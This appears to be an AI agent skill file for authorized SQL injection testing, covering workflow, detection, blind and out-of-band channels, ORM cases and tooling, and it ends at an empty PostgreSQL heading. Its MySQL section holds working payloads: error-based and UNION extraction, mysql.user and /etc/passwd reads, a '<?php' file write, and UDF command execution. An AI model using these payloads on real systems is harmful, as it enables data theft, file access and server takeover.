---
name: offensive-sqli
description: SQL injection testing for authorized assessments: detect, confirm, and characterize error-based, blind, and out-of-band injection across engines and ORM layers when validating data-access controls.
---

# SQL Injection

> Systematic, authorized proof-of-concept testing for SQL injection across error-based, blind, out-of-band, and ORM-mediated data access.

## Overview

**Level:** <kbd>Foundations</kbd> · **Authorization:** <kbd>Required — gate before any active step</kbd>

SQL injection occurs when attacker-controlled input is incorporated into a SQL statement without adequate parameterization, allowing the structure of the query to change. The result can range from authentication bypass and data disclosure to unauthorized modification, depending on database privileges and application design. Modern stacks reduce classic injection through parameterized queries and ORMs, but injection persists in raw queries, dynamic ordering and filtering, search builders, reporting endpoints, stored procedures, and second-order flows.

This skill covers authorized testing only, at proof-of-concept level. The goal is to prove that input can alter query logic and to characterize impact with minimal data access: a version string, a boolean differential, a controlled delay, or a single canary row. It does not cover destructive statements, bulk extraction, persistence, or privilege escalation beyond what is needed to describe risk accurately.

Key concepts the tester must hold throughout:

- Injection point: the parameter, header, cookie, JSON field, or stored value whose content reaches the query.
- Context: numeric, quoted string, LIKE pattern, IN list, ORDER BY, LIMIT, table or column identifier, or a nested subquery.
- Channel: in-band (response contains results or errors), blind (only a boolean or timing difference), or out-of-band (database initiates a network interaction to a controlled listener).
- Engine: MySQL/MariaDB, PostgreSQL, Microsoft SQL Server, Oracle, SQLite, and compatible derivatives differ in syntax, functions, error text, and metadata.
- Privilege context: the database account used by the application determines what a confirmed injection could reach; record it when it can be proven safely, and never assume it.

> **The principle:** A finding is only complete when the injection point, context, channel, engine, and reproducible differential are all recorded. A scanner alert alone is a lead, not a finding.

## When to use

Use this skill when any of the following applies during an authorized assessment:

- An endpoint accepts identifiers, search terms, filters, sort keys, or report parameters that plausibly map to database queries.
- Responses contain database error text, stack traces naming a driver or ORM, or inconsistent behavior between syntactically similar inputs.
- An API exposes flexible querying: GraphQL arguments, OData filters, JSON query objects, bulk lookup arrays, or export/report builders.
- Authentication, password reset, or tenant-scoping logic depends on values the client supplies and authorization failures are suspected to be query flaws.
- Code review or a prior report flags raw SQL, string concatenation, unsafe query-builder usage, or dynamic SQL inside stored procedures.
- A WAF or filter appears to block naive probes but the underlying query path has not been verified with encoding and syntax variants.
- Retesting a previously reported injection after a fix, to confirm the fix parameterizes all variants and not only the reported payload.

Do not use this skill as the primary method when:

- The issue is NoSQL operator injection, LDAP injection, or XPath injection; those share methodology but need their own syntax and payload discipline — use the dedicated sibling skills `offensive-nosql-injection` and `offensive-ldap-xpath-injection` for them.
- The target has no database-backed behavior in scope.
- Permission does not cover active probing of the relevant endpoints.

## Authorization & scope

> [!CAUTION]
> **Authorization gate.** Before any active step, record the target, the scope, and the permission. Do not send a single injection probe until this record exists.

Record, at minimum:

| Field | What to record |
|---|---|
| Target | Hostnames, base URLs, applications, and API versions in scope |
| Scope | Included paths, parameters, accounts, tenants, and environments |
| Exclusions | Endpoints, data sets, third parties, and actions explicitly out of scope |
| Permission | Engagement name, authorizer, date window, and rules of engagement reference |
| Accounts | Test accounts, roles, and tenant IDs supplied for the assessment |
| Data limits | Maximum rows, proof depth, and prohibited data categories |
| Rate limits | Request-rate ceiling, concurrency ceiling, and quiet hours if any |
| Stop conditions | Errors, latency, lockouts, or business impact that require pausing |
| Contacts | Technical and escalation contacts for suspected impact |

Authorization rules:

- Authorized use only. Test only systems, accounts, and data named in scope.
- Prefer staging or dedicated test tenants when they mirror production logic.
- Use canary and test-owned records first. Avoid accessing real user data; if a proof requires data, use the minimum sample that proves the channel.
- Never run destructive statements. No DROP, TRUNCATE, DELETE, UPDATE, or INSERT against production data as a proof technique.
- Never attempt bulk extraction, credential dumping, or file read/write on the database host as a default step. If the engagement explicitly authorizes a deeper proof, record that authorization separately before proceeding.
- Respect lockout and availability: stop time-based testing if latency begins to affect other users, and report the observation instead of pushing further.
- If an out-of-scope system responds to an out-of-band probe, stop, preserve the evidence, and notify the authorizer before any follow-up.
- Treat any real personal data encountered incidentally as sensitive evidence: minimize, redact in reports, and handle per the engagement data rules.

## Workflow

```mermaid
flowchart LR
    A["1 · Map the data-access surface"] --> B["2 · Detect candidate injection points"] --> C["3 · Confirm and classify the channel"] --> D["4 · Fingerprint the engine and context"] --> E["5 · Characterize impact at proof depth"] --> F["6 · Validate defenses and variants"] --> G["7 · Document, report, and retest"]
```

### Phase 1 - Map the data-access surface

1. Enumerate endpoints that read or write persistent data: search, detail, list, filter, sort, pagination, export, import, login, and reporting.
2. For each endpoint, list every input vector: query string, POST body, JSON fields, XML nodes, headers, cookies, path segments, and file metadata.
3. Note the expected type of each input (integer ID, slug, date, enum, free text) and how the UI normally constrains it.
4. Capture a clean baseline request and response for each vector, including status, length, timing, and key body markers.
5. Identify the likely engine from headers, error pages, technology signals, session behavior, and any prior engagement knowledge. Treat this as a hypothesis to confirm, not a fact.
6. Prioritize vectors: unauthenticated before authenticated, ID lookups and search before low-traffic reporting, and raw-looking parameters before strongly typed ones.

### Phase 2 - Detect candidate injection points

1. Send a single quote and a double quote in string contexts and observe error, status, or length changes against baseline.
2. Send balanced syntax probes: a quote followed by a comment sequence, and a quote-quote pair, to distinguish escaping from true syntax errors.
3. In numeric contexts, send arithmetic differentials: a value, the same value expressed as an expression that evaluates to it, and an expression that evaluates to a different value.
4. Test boolean pairs: a condition that is always true and one that is always false, appended in a syntactically plausible way for the guessed context.
5. Vary one input at a time. Keep method, headers, session, and other inputs constant so the differential is attributable.
6. Record every anomaly, including intermittent ones, with the exact request. Intermittent errors often indicate load-balanced nodes with uneven fixes.

### Phase 3 - Confirm and classify the channel

1. Reproduce the anomaly at least twice. A single 500 response is not proof.
2. Classify the channel: in-band error, in-band union, boolean-blind, time-blind, or out-of-band.
3. Confirm with a negative control: a benign input of similar shape and length must not produce the signal.
4. Confirm with a graded control where possible: two different true conditions and two different false conditions should sort consistently.
5. Measure timing baselines before any delay test: at least five baseline samples, then compare delay samples against the distribution, not a single request.
6. Decide the minimum proof needed for the report and stop expanding once that proof is stable.

### Phase 4 - Fingerprint the engine and context

1. Use engine-specific functions and comment styles to confirm the hypothesis from Phase 1, changing one function at a time.
2. Determine the context precisely: quoted or numeric, number of surrounding predicates, presence of LIKE, IN, ORDER BY, or a subquery.
3. For union-based proofs, determine column count by null-padding increments and column types by placing typed markers in one position at a time.
4. Identify the current database, schema, and database user only when the engagement permits metadata reads and only at proof depth.
5. Note stacked-query behavior: whether a second statement executes at all. Record the result; do not use stacking for modification.

### Phase 5 - Characterize impact at proof depth

1. Prove read impact with metadata or a single known test record, not with bulk rows from real tables.
2. Prove authentication impact, if relevant, only with test accounts and only to show the logic bypass, not to access a real user session.
3. Prove write-path relevance by reasoning from privileges and code paths when direct write proof would be destructive. State clearly that it is inferred.
4. Check second-order potential: whether a stored value later reaches a query in an admin, export, or batch context.
5. Assess tenant isolation: whether an injection in one tenant context can reference another tenant's test records, using only supplied test tenants.

### Phase 6 - Validate defenses and variants

1. Retest the confirmed point with encoding, case, whitespace, and comment variants to understand whether a filter, rather than parameterization, is producing any blocking behavior.
2. Test sibling parameters and sibling endpoints that share the query builder. Fixes are often applied to one parameter only.
3. Test the same vector through alternate content types the API accepts (form, JSON, multipart) because parsers differ.
4. If a WAF is present, distinguish WAF blocking from application fixing: a blocked payload with a still-injectable backend is a defense-in-depth note, not a closed finding.

### Phase 7 - Document, report, and retest

1. Assemble the evidence pack per the Evidence & reporting section.
2. Write the finding with business impact stated in terms of data and trust boundaries, not payload cleverness.
3. Propose remediation: parameterization, allow-listing for identifiers, and least-privilege database accounts.
4. After a fix, retest the original proof, its variants, and sibling vectors, and record the retest result with dates.

## Techniques

### Detection probes by context

| Context | Benign probe pattern | Positive signal | False-positive trap |
|---|---|---|---|
| Quoted string | Single quote alone | Syntax error or 500 vs baseline 200 | Input validation rejecting quotes generically |
| Quoted string | Escaped or doubled quote pair | Normal response restored | Application strips quotes before querying |
| Numeric | Expression equal to original value | Same record returned as baseline | Framework coerces input to integer first |
| Numeric | Expression off by one | Different or empty result set | Pagination or caching masking the difference |
| LIKE pattern | Percent wildcard in search term | Result set broadens predictably | Search implemented in a search engine, not SQL |
| IN list | Single value vs parenthesized pair | Both accepted with consistent results | API parses comma lists in application code |
| ORDER BY | Valid column name vs expression | Ordering changes or error differs | Sort applied in memory after retrieval |
| Date filter | Valid date vs date expression | Equivalent results for equivalent dates | Strict date parser rejects all non-dates equally |
| JSON field | Quote inside nested string value | Error surfaces from data layer | JSON parser error confused with SQL error |
| Header or cookie | Quote in rarely validated header | Error or differential appears | Header never reaches any query |

### Error-based techniques

Error-based injection extracts information or proves control through database error messages returned to the client or logged in a visible response.

| Variant | Mechanism | Typical signal | Notes |
|---|---|---|---|
| Syntax error differential | Malformed input breaks statement parsing | Driver error naming the engine | Proves reachability, not data access |
| Type conversion error | Forced conversion of extracted text to a numeric type | Error text embeds the converted value | Engine-specific; keep values to metadata |
| XML function error | Malformed XML path forces value into error | Error contains the queried string | Common on older MySQL and Oracle patterns |
| Geometry or JSON function error | Invalid argument to a typed function | Error echoes the supplied expression result | Requires verbose errors enabled |
| Duplicate key error | Insert-path condition forces a key collision | Error names the duplicated value | Use only with test records on insert paths |
| Division or overflow error | Conditional arithmetic error | Error appears only when condition is true | Can serve as a boolean oracle without delays |
| Stacked error | Second statement errors visibly | Distinct second error in response | Rare; many drivers disable multi-statements |

Edge cases and signals:

- Custom error pages may hide engine text but preserve status and length differentials; treat those as blind, not error-based.
- Errors may appear only in an API error envelope field, a GraphQL errors array, or a downloaded export file. Inspect the full response, not only the rendered page.
- Intermittent error text across nodes suggests partial deployment of a fix or of verbose-error settings. Record node indicators such as headers or cookies.
- An error that names a table or column is strong context evidence. Quote it verbatim in the evidence pack with secrets redacted.

### Union-based techniques

Union-based injection appends a controlled SELECT whose results are rendered in the normal response. Use it only to prove the channel with metadata or marker values.

| Step | Technique | Signal | Edge case |
|---|---|---|---|
| Column count | Append UNION SELECT with growing NULL list | Error disappears at correct count | ORDER BY position errors can mimic this |
| Column count alt | ORDER BY ordinal increments | Error starts past the real count | Only works when ordering reaches the query |
| Type mapping | Place a unique string marker per column | Marker renders in the response | Numeric columns may reject string markers |
| Type mapping alt | Place numeric and date markers separately | Identifies typed columns | Implicit conversion can hide mismatches |
| Data proof | Select version or current database as marker | Value renders in a result field | Keep to metadata; no real table rows needed |
| Filter evasion | Match original WHERE with an impossible condition | Only union rows render | Original rows may still render in counts or totals |

Notes:

- Comments terminate the trailing query fragment; the comment style must match the engine and the transport encoding.
- Some frameworks render only the first row, only specific fields, or escaped HTML. A marker that appears encoded still proves the channel.
- If results are paginated or sorted after retrieval, the union rows may land on a later page. Check counts and all pages before concluding failure.

### Boolean-based blind techniques

Boolean-blind injection infers one bit at a time from a stable true/false difference in the response when no data or error is returned directly.

| Oracle type | True signal | False signal | Reliability control |
|---|---|---|---|
| Content length | Baseline-length response | Shorter or empty response | Compare against two known-true baselines |
| Status code | 200 for true | 404 or 403 for false | Confirm codes are condition-driven, not rate limits |
| Body marker | Marker string present | Marker absent | Choose a marker unique to the result set |
| Redirect behavior | Redirect to detail page | Redirect to list or error | Follow or not follow consistently |
| Row count field | Count field increments | Count stays at zero | Use counts the API itself returns |
| Response hash | Stable hash for true class | Stable hash for false class | Exclude timestamps, tokens, and ads from hashing |

Method discipline:

- Extract metadata character by character only to proof depth: for example, the first characters of the version string or the length of the database name. Full extraction is out of scope for a standard proof.
- Prefer binary search over linear comparison when checking character values; it reduces request volume and noise.
- Re-verify each inferred character with a second condition form before recording it. Blind inference without verification produces false findings.
- Watch for response caching that freezes the oracle. Add a cache-busting benign parameter if the application tolerates it, and note its use.
- Rate-limit yourself. Boolean extraction is request-heavy; agree the volume in the scope record and stay well under it.

### Time-based blind techniques

Time-based injection uses a conditional delay as the oracle when content does not change at all.

| Engine family | Delay mechanism concept | Signal | Risk control |
|---|---|---|---|
| MySQL / MariaDB | Conditional sleep function | Response delayed only when true | Use short delays; measure baseline jitter |
| PostgreSQL | Conditional pg sleep call | Delay correlates with condition | Avoid in long transactions; watch locks |
| SQL Server | Conditional wait statement | Stacked or batched delay | Often needs statement batching; note driver limits |
| Oracle | Conditional heavy function or sleep package | Delay or timeout pattern | Heavy functions can load the server; prefer sleep |
| SQLite | Conditional heavy computation | Measurable slowdown | No native sleep; keep computation small |

Method discipline:

- Establish baseline latency distribution first: minimum, median, and spread over at least five to ten requests at the same time of day.
- Use the smallest delay that stands clearly above jitter, typically two to five seconds for a proof, never tens of seconds by default.
- Run each timing test at least three times per condition. A single slow response proves nothing on a shared network.
- Interleave true, false, and baseline requests to detect global slowdowns that would otherwise look like positive results.
- Stop immediately if delays begin to queue or affect other sessions. Record partial results as inconclusive rather than forcing a conclusion.
- Time-based proofs are the most disruptive blind channel. Prefer boolean or error oracles whenever they exist.

### Out-of-band techniques

Out-of-band (OOB) injection causes the database server to initiate an interaction, usually DNS or HTTP, to infrastructure the tester controls. Use OOB only when in-band and blind channels fail, and only with listener infrastructure approved in the scope record.

| Vector | Mechanism | Evidence captured | Constraint |
|---|---|---|---|
| DNS exfiltration of a marker | Database resolves a unique subdomain | Query name and timestamp at listener | Only metadata markers; never real data values |
| HTTP interaction | Database calls a unique URL | Source IP, headers, timestamp | Some engines need elevated privileges or features |
| SMB or file interaction | Database attempts a file path access | Connection attempt at listener | Legacy pattern; often blocked by egress rules |
| DNS-only proof | Lookup of a static unique name | Proves execution without data content | Best default OOB proof: no value encoded at all |

Rules for OOB work:

- Use a unique subdomain or token per test case so callbacks are attributable.
- Encode at most a short synthetic marker. Never encode real table content, credentials, or personal data into a DNS name or URL.
- Confirm the callback source is plausibly the database tier, not the app server, a proxy, or a security scanner that followed the same path.
- Absence of a callback is inconclusive: egress filtering, DNS caching, and disabled features all suppress OOB. Record it as not observed, not as safe.
- Shut down or rotate listener tokens after the test window so late callbacks are not mistaken for new activity.

### Database-specific notes

| Engine | Comment styles | String concatenation | Metadata source | Distinctive behavior |
|---|---|---|---|---|
| MySQL / MariaDB | Hash, double-dash space, C-style | CONCAT function; pipe only in special modes | information_schema | Backtick identifiers; version comments can execute |
| PostgreSQL | Double-dash, C-style | Double-pipe operator or CONCAT | information_schema and pg_catalog | Dollar quoting; strong typing causes cast errors |
| SQL Server | Double-dash, C-style | Plus operator or CONCAT | INFORMATION_SCHEMA and sys views | Bracket identifiers; batching often enabled |
| Oracle | Double-dash, C-style | Double-pipe or CONCAT | ALL and USER views, dual table | Requires FROM dual for bare selects; ROWNUM quirks |
| SQLite | Double-dash, C-style | Double-pipe operator | sqlite_master | Single-file model; limited user and privilege concepts |
| MariaDB vs MySQL | Same family | Same family | Same family | Function availability diverges by version; verify |

Additional engine notes:

- Version comments in MySQL can hide keywords from naive filters while still executing. Note their presence as a filter-bypass observation.
- PostgreSQL cast errors are a rich error oracle but also a common false positive when the application itself casts user input.
- SQL Server error messages often include line numbers and procedure names. Record them; they pinpoint the vulnerable code unit for developers.
- Oracle requires careful handling of the dual table and of date formats; many apparent failures are format issues, not failed injection.
- SQLite is common in mobile backends, local sync APIs, and test fixtures that reach production. Its injection impact depends entirely on the host app.

### Second-order, stored, and wide-context injection

| Pattern | How it arises | Where it fires | Testing note |
|---|---|---|---|
| Second-order | Input stored safely, later concatenated into another query | Admin panel, export, batch job | Plant a test marker, then exercise likely trigger paths |
| Stored procedure dynamic SQL | Procedure builds SQL from parameters internally | Database tier only | Parameterized call does not guarantee safe internals |
| Report builder | User picks columns, filters, and groupings | Scheduled or exported reports | Test identifier positions, not only value positions |
| ORDER BY injection | Sort key or direction reaches the statement | List and dashboard endpoints | Values cannot be parameterized; allow-list is the fix |
| Identifier injection | Table or column name is user-influenced | Admin tools, multi-tenant routers | Quote and allow-list behavior differs per engine |
| LIMIT injection | Page size or offset concatenated as text | Paginated APIs | Some drivers reject parameterized limits, inviting raw code |
| Full-text and JSON paths | Search syntax or JSON path built by string | Search and document stores | Errors may come from the path parser, not SQL itself |
| Bulk ID lookup | Array of IDs joined into an IN clause | Bulk APIs, permission checks | Test array elements individually and as a group |

### ORM and query-builder cases

ORMs parameterize ordinary value bindings, but several patterns reintroduce injection. Treat each row as a review and testing hypothesis.

| Pattern | Risk | Test focus | Safe alternative |
|---|---|---|---|
| Raw query fragments in ORM | Developer-supplied SQL with interpolation | Any endpoint backed by flagged code | Bound parameters for every value |
| Raw WHERE or ORDER strings | Whole clause supplied as text | Filter and sort endpoints | Builder methods plus allow-listed columns |
| String-formatted queries | Language-level formatting before the ORM call | Search and reporting code | Parameter binding, never formatting |
| Dynamic model or table selection | Identifier chosen from request data | Multi-tenant and admin endpoints | Server-side mapping from enum to identifier |
| Query-builder identifier quoting bypass | User input used as column or alias | Flexible query APIs | Explicit allow-list validation |
| Native query in JPA or similar | Handwritten query with concatenation | Legacy modules behind modern UIs | Named parameters throughout |
| Sequelize, Knex, or similar raw bindings misuse | Binding count or order mismatch | Complex filter endpoints | Reviewed raw use with tests |
| Django or Rails extra/raw methods | Raw SQL escape hatches | Search, analytics, migrations | Parameterized extras; code review gate |
| GraphQL resolver hand-rolled SQL | Resolver builds SQL from arguments | GraphQL APIs | Same discipline as REST: bind all values |
| NoSQL-looking JSON passed to SQL JSON functions | Path or operator built from input | Document-column queries | Validate paths against an allow-list |

ORM-specific working notes:

- A parameterized ORM call can still be vulnerable if the developer binds the wrong variable, for example binding a sanitized copy while concatenating the original. Code-assisted testing should trace the exact variable.
- Like-pattern injection through an ORM is usually wildcard abuse rather than syntax injection. Classify it correctly: escaping of percent and underscore is the relevant control.
- ORM logging in debug or staging often prints the final SQL. When the engagement includes log access, use it to confirm context quickly and to verify the fix.
- Migrations, seeders, and admin import tools frequently use raw SQL and are forgotten in fixes. Include them in sibling checks when in scope.

### Filter, WAF, and encoding bypass considerations

Bypass testing exists to measure whether a control is parameterization or merely pattern blocking. Keep every variant at proof level.

| Bypass class | Idea | What it proves | Caution |
|---|---|---|---|
| Case variation | Mixed-case keywords | Filter is case-sensitive text matching | Engines accept any case; apps may normalize |
| Inline comments | Comments between tokens | Filter does not parse SQL structure | Comment support varies by engine |
| Whitespace alternatives | Tabs, newlines, or comments as separators | Filter expects single spaces | Transport may normalize whitespace first |
| Double encoding | Encoding applied twice, decoded twice in stack | Layered decode mismatch | Only relevant when two decoders exist |
| Unicode and charset tricks | Alternative character encodings | Charset mismatch between filter and database | Can corrupt legitimate data; test with markers only |
| Keyword fragmentation | Comments or version syntax inside keywords | Naive keyword blocklist | Primarily a MySQL-family observation |
| Null byte handling | Embedded null in string | Language and driver handling mismatch | Modern stacks usually reject; note and move on |
| Parameter pollution | Same parameter supplied twice | Parser picks a different copy than the filter | Record which copy the app used as evidence |

Rules:

- A bypass proves the filter is incomplete; it does not raise severity by itself. Severity follows data impact and privileges.
- Do not chain bypasses into extraction during a standard proof. One stable bypass plus the original proof is sufficient.
- If only the WAF blocks and the application is properly parameterized, report the application as not injectable and note WAF behavior separately.

### Chaining and impact reasoning

| Chain | Precondition | Realistic effect | Proof boundary |
|---|---|---|---|
| Injection to auth bypass | Login query uses injectable identifier | Session as a test account | Test accounts only |
| Injection to tenant crossing | Tenant predicate is injectable | Reading another test tenant marker | Supplied test tenants only |
| Injection to stored XSS | Injected or stored value later rendered raw | Script execution in another context | Coordinate with XSS testing; marker only |
| Injection to SSRF-like OOB | Database can make network calls | Callback to controlled listener | Synthetic markers only |
| Injection to file access | Engine and privileges allow file functions | Often claimed, rarely needed | Do not read host files without explicit authorization |
| Injection to privilege insight | Metadata exposes roles and grants | Accurate risk statement | Metadata at proof depth only |

State inferred impact as inferred. A report that separates proven impact from plausible impact is more credible and more actionable than one that merges them.

## Tooling

> [!TIP]
> Use tools to repeat and measure precisely, not to replace manual confirmation. Every automated claim must be reproduced manually before it becomes a finding.

| Tool | Use in this skill | Discipline |
|---|---|---|
| Terminal (curl or equivalent) | Replay exact requests, diff responses, time samples | Save commands and outputs verbatim for evidence |
| Browser developer tools | Observe real request shapes, storage, and client behavior | Test the request the app actually sends, not a guess |
| Burp Suite via Burp MCP | Intercept, repeat, and vary requests systematically; compare responses | Drive Repeater-style iteration through the MCP bridge; keep one variable changed per iteration |
| Burp history and search | Find sibling endpoints sharing a parameter name | Review history before expanding scope of testing |
| sqlmap | Automated detection and channel confirmation on authorized targets | Start with detection-only settings; disable extraction defaults; verify every hit manually |
| Custom scripts (Python or shell) | Boolean and timing oracle loops with statistics | Log every request and response class; enforce rate ceilings in code |
| DNS and HTTP listener (tester-controlled) | Out-of-band callback capture | Unique tokens per case; approved infrastructure only |
| Database client (when credentials are supplied) | Verify schema, privileges, and fix behavior directly | Read-only account preferred; never required for a web proof |
| Diff and hashing utilities | Compare baseline, true, and false responses | Exclude volatile fields before comparing |
| Spreadsheet or notebook | Request log, timing samples, and inference records | One row per request; no result recorded from memory |

Tooling notes:

- Through Burp MCP, use the proxy history to establish baselines and the repeater workflow to hold all request parts constant except the probe.
- Configure sqlmap conservatively: low threads, explicit risk and level, no operating-system or file-system options, and no dump options in a standard assessment. Record the exact command line in the evidence pack.
- Automate blind inference only after the oracle is proven stable manually. Automation on an unstable oracle manufactures false data at scale.
- Keep tool versions in the report appendix. Engine behavior and tool output formats change between versions.

## Deep dive: MySQL and MariaDB

MySQL and MariaDB share most syntax, but function availability, strictness, and default SQL modes diverge by version. Confirm the exact flavour before trusting any payload: `SELECT VERSION()` returns strings such as `8.0.36` for MySQL and `10.11.6-MariaDB` for MariaDB, and that single string decides which error functions, JSON functions, and privilege checks will behave as documented in the MySQL Reference Manual and the MariaDB Knowledge Base.

Lab target used throughout this deep dive: `http://sqli-lab.local` running a product lookup at `/product?id=1`, backed by MySQL 8.0, with a test account `labuser` and a test database `labshop`. Every payload below is written against that shape; adjust only the parameter position, not the syntax, when replaying it in an engagement.

### Fingerprinting MySQL

Reliable fingerprints, in order of confidence:

- Error text containing `You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version` is unique to the MySQL family.
- The backtick identifier quote works: `` SELECT `name` FROM `products` `` parses on MySQL and fails on PostgreSQL, SQL Server, and Oracle.
- The `#` comment terminates a statement fragment: `1 AND 1=1#` works on MySQL and is a syntax error on the other engines in this skill.
- Version comments execute conditionally: `/*!50000 SELECT*/` runs its contents only on MySQL 5.0.0 and later, and is an ordinary comment everywhere else.
- `@@version`, `@@datadir`, `@@hostname`, and `@@global.secure_file_priv` are MySQL-family system variables with no direct equivalent spelling on other engines.

Fingerprint sequence against the lab target:

```http
GET /product?id=1' HTTP/1.1
Host: sqli-lab.local
```

Expected: HTTP 500 with the MySQL syntax-error text quoted above, naming the fragment near the injected quote.

```http
GET /product?id=1/*!50000%20AND%201=1*/ HTTP/1.1
Host: sqli-lab.local
```

Expected: the normal product row returns, because the version comment executed and the condition is true. Replacing `1=1` with `1=2` should remove the row. That true/false pair through a MySQL-only construct is stronger evidence than error text alone, because error text can be spoofed by a custom error page and a version comment cannot.

### Error-based extraction in MySQL

Error-based extraction forces the value you want into the text of an error the application returns. Use it only for metadata and test records, at the same proof depth as every other channel in this skill.

`EXTRACTVALUE` and `UPDATEXTML` (deprecated in MySQL 8.0, removed from newer releases, still common on 5.7 estates):

```sql
1 AND EXTRACTVALUE(1, CONCAT(0x7e, VERSION(), 0x7e))
```

The engine raises `XPATH syntax error: '~8.0.36~'` and the version string is inside the error. The `0x7e` marker is a tilde; hex literals avoid quote-escaping problems when the surrounding context already uses single quotes.

```sql
1 AND UPDATEXML(1, CONCAT(0x7e, (SELECT DATABASE()), 0x7e), 1)
```

Same mechanism through the XML update path; useful when a filter blocks the word `EXTRACTVALUE` but not `UPDATEXML`.

`EXP` overflow (MySQL 5.5.x era, still seen on long-lived installs):

```sql
1 AND EXP(~(SELECT * FROM (SELECT VERSION())x))
```

On affected versions the double-negation overflow error leaks the subquery result. On MySQL 8.0 this returns a clean error with no value; record a negative result as version information, not as absence of injection.

`GTID_SUBSET` and `GTID_SUBTRACT` error leak (MySQL 5.6 and later):

```sql
1 AND GTID_SUBSET(CONCAT(0x7e, VERSION(), 0x7e), 1)
```

Raises an error containing the concatenated string when the first argument is not a valid GTID set.

Duplicate-entry leak on an insert or update path, using a test-owned row only:

```sql
1 AND (SELECT 1 FROM (SELECT COUNT(*), CONCAT(VERSION(), 0x7e, FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)
```

The `FLOOR(RAND(0)*2)` grouping trick produces `Duplicate entry '8.0.36~1' for key 'group_key'` on vulnerable versions. It is noisy and version-sensitive; prefer `EXTRACTVALUE` when verbose XML errors are available.

JSON function errors (MySQL 5.7 and later):

```sql
1 AND JSON_EXTRACT('{"a":1}', CONCAT('$."', VERSION(), '"'))
```

Malformed path errors can echo the constructed path. Behaviour varies sharply by minor version, so treat this as a secondary oracle, never the first proof attempted.

Practical rules for MySQL error-based work:

- Cap the extracted value. Error messages truncate; `SUBSTRING(VERSION(),1,31)` keeps the proof inside the visible portion of the message.
- Extract the length first with a boolean or error condition on `LENGTH(DATABASE())`, then extract characters, so a truncated read is not mistaken for the whole value.
- One function per request. Stacking two error functions makes it impossible to attribute which one fired.
- Record the full error verbatim. MySQL error numbers matter: 1064 is syntax, 1146 is missing table, 1045 is access denied, 1241 is operand cardinality. The number is evidence.

### UNION typing in MySQL

MySQL is loosely typed in UNION. A string marker placed in an integer column usually still renders, because MySQL coerces types instead of rejecting the union. That makes column mapping faster than on PostgreSQL or Oracle, and also makes false confidence easier: a marker rendering does not prove the original column was a string column.

Column-count discovery:

```sql
-1 UNION SELECT NULL#
-1 UNION SELECT NULL,NULL#
-1 UNION SELECT NULL,NULL,NULL#
-1 UNION SELECT NULL,NULL,NULL,NULL#
```

Increase the NULL list until the error disappears. On the lab target the product query has three columns, so the third request succeeds. The `-1` id suppresses the original row so only union rows render; when the application refuses negative ids, use `1 AND 1=2 UNION SELECT ...` instead.

Type and position mapping:

```sql
-1 UNION SELECT 111, 'muse-marker-7f3a', 333#
```

Whichever position renders `muse-marker-7f3a` is a string-displaying position. Then place the proof value there:

```sql
-1 UNION SELECT 111, CONCAT(0x7e, VERSION(), 0x7e, DATABASE(), 0x7e, USER(), 0x7e), 333#
```

`USER()` returns the account the application connects as, for example `labapp@sqli-lab.local`; `CURRENT_USER()` returns the authenticated account used for privilege checks. They differ when views or stored routines use definer rights, and the difference itself is reportable context.

`GROUP_CONCAT` collapses many rows into one rendered field, which matters when the page renders only the first row:

```sql
-1 UNION SELECT 111, GROUP_CONCAT(table_name SEPARATOR 0x2c), 333 FROM information_schema.tables WHERE table_schema = DATABASE()#
```

Default `group_concat_max_len` is 1024 bytes; a truncated list is a display limit, not the full schema. For a proof, listing the first few table names is enough. Never use `GROUP_CONCAT` to pull a whole table of real rows.

MariaDB differences that affect UNION work:

- MariaDB accepts `UNION ALL` and `UNION DISTINCT` identically to MySQL, but its optimizer materializes derived tables differently, so timing side channels calibrated on MySQL do not transfer.
- MariaDB supports `EXCEPT` and `INTERSECT` from 10.3 onward; MySQL added them in 8.0.31. A successful `EXCEPT` probe is a useful version discriminator.
- MariaDB's `information_schema` exposes additional tables such as `information_schema.PLUGINS` with the same shape; do not treat extra metadata tables as a finding.

### MySQL metadata map

The minimum metadata reads for a proof, and nothing beyond them without separate authorization:

```sql
SELECT schema_name FROM information_schema.schemata;
SELECT table_name FROM information_schema.tables WHERE table_schema = DATABASE();
SELECT column_name, column_type FROM information_schema.columns WHERE table_name = 'products';
SELECT user, host FROM mysql.user;
SELECT grantee, privilege_type FROM information_schema.user_privileges WHERE grantee = "'labapp'@'sqli-lab.local'";
```

Notes:

- `information_schema` is readable by every authenticated session for objects the session can see; an empty result usually means the account has no grants on that schema, not that the schema is empty.
- `mysql.user` requires privileges most application accounts do not have. A permission error there is itself evidence about the privilege context.
- Read `@@global.secure_file_priv` before claiming any file capability: a directory path means file operations are confined to it, `NULL` means file operations are disabled, and an empty string means unrestricted. Most hardened MySQL 8.0 installs return a directory.

### MySQL file and OS paths

These paths exist so the tester can describe risk accurately and recognize them in code review. Executing them against a real host requires the separate, explicit authorization recorded in the scope gate; they are not part of a standard proof.

`LOAD_FILE`:

```sql
-1 UNION SELECT 111, LOAD_FILE('/etc/passwd'), 333#
```

Returns NULL when the account lacks the `FILE` privilege, when `secure_file_priv` excludes the path, or when the file is larger than `max_allowed_packet`. NULL is therefore ambiguous: it does not prove the file is absent. In a report, state the preconditions instead of claiming a read that returned NULL.

`INTO OUTFILE` and `INTO DUMPFILE`:

```sql
SELECT 'muse-canary' INTO OUTFILE '/var/lib/mysql-files/canary.txt';
SELECT UNHEX('3c3f706870') INTO DUMPFILE '/var/lib/mysql-files/probe.bin';
```

`OUTFILE` writes text with escaping and refuses to overwrite an existing file; `DUMPFILE` writes binary verbatim, one row only, and also refuses to overwrite. Both need the `FILE` privilege and a writable path inside `secure_file_priv`. The classic web-shell outcome additionally requires that the writable directory be inside the web root and that the web server execute files from it — three separate preconditions that a report must list individually rather than collapsing into "remote code execution".

User-defined functions (UDF loading):

The historical path loads a shared library exporting `sys_exec` or similar functions:

```sql
CREATE FUNCTION sys_exec RETURNS INTEGER SONAME 'lib_mysqludf_sys.so';
SELECT sys_exec('id');
```

Modern MySQL makes this hard by design: the plugin directory is not writable by the SQL account on a correctly installed server, `CREATE FUNCTION ... SONAME` requires the library to already exist there, and MySQL 8.0 signs and validates components differently from the 5.x era. When reviewing a target, check whether the plugin directory and the web root overlap and whether the account holds `INSERT` on `mysql.func` (older versions) — those are the facts that decide whether the path is real or theoretical.

General-log poisoning, the other historical file-to-shell path, requires `SET GLOBAL general_log = 'ON'` plus control of `general_log_file`, both administrative operations no application account should hold. Finding those grants on an application account is a privilege finding in its own right, independent of any injection.

## Deep dive: PostgreSQL

